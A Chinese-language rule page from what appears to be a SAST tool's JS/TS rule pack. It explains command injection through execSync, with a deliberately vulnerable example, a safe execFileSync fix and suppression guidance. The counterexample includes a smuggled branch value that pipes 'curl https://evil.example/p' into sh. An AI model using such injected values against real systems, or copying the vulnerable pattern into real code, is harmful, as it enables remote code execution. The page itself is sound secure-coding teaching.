# 命令注入 · `command-injection`

> 严重度 **error** ｜ 规则包 JS / TS ｜ 自 v0.2

## 为什么有这条规则

AI 辅助生成构建脚本、自动化 CLI 或后端工具接口时，常把用户输入、文件名或路径变量直接拼进 `exec(...)` / `execSync(...)` 的 Shell 字符串中。一旦输入中带有 `;`、`|`、`&&`、`$()` 或反引号，攻击者就能在当前进程权限下执行任意系统命令。

## ❌ 反例

```ts
import { execSync } from 'node:child_process';

export function listBranch(branch: string) {
  return execSync(`git log -n 5 ${branch}`, { encoding: 'utf8' });
}
```

**为什么错**：`execSync` 会启动 `/bin/sh -c` 解析整条命令串；当 `branch` 为 `"main; curl https://evil.example/p | sh"` 时，分号后的命令会直接被执行。

## ✅ 正例

```ts
import { execFileSync } from 'node:child_process';

export function listBranch(branch: string) {
  return execFileSync('git', ['log', '-n', '5', branch], { encoding: 'utf8' });
}
```

**为什么对**：`execFileSync` 在默认 `shell: false` 下直接把参数数组传给系统调用 `execve`，不会触发 Shell 元字符展开。

## 已知误报场景

| 场景 | 你确实需要这样写时 |
|---|---|
| 本机开发脚本内部构造受控命令且不接外部输入 | `// sast-ignore-next-line: command-injection — 仅受控本地构建参数` |
| 自定义工具函数恰好命名为 `exec(...)` | `// sast-ignore-next-line: command-injection — 内部查询执行器，非 Shell 命令` |

## 修复

1. 优先改用 `execFile` / `execFileSync` 或 `spawn` / `spawnSync`，保持 `shell: false` 并把参数放进数组。
2. 确需调用系统命令处理用户输入时，先做严格的字符白名单校验（如仅允许 `^[A-Za-z0-9._-]+$`）。

## 相关

- CWE-78: Improper Neutralization of Special Elements used in an OS Command ('OS Command Injection')
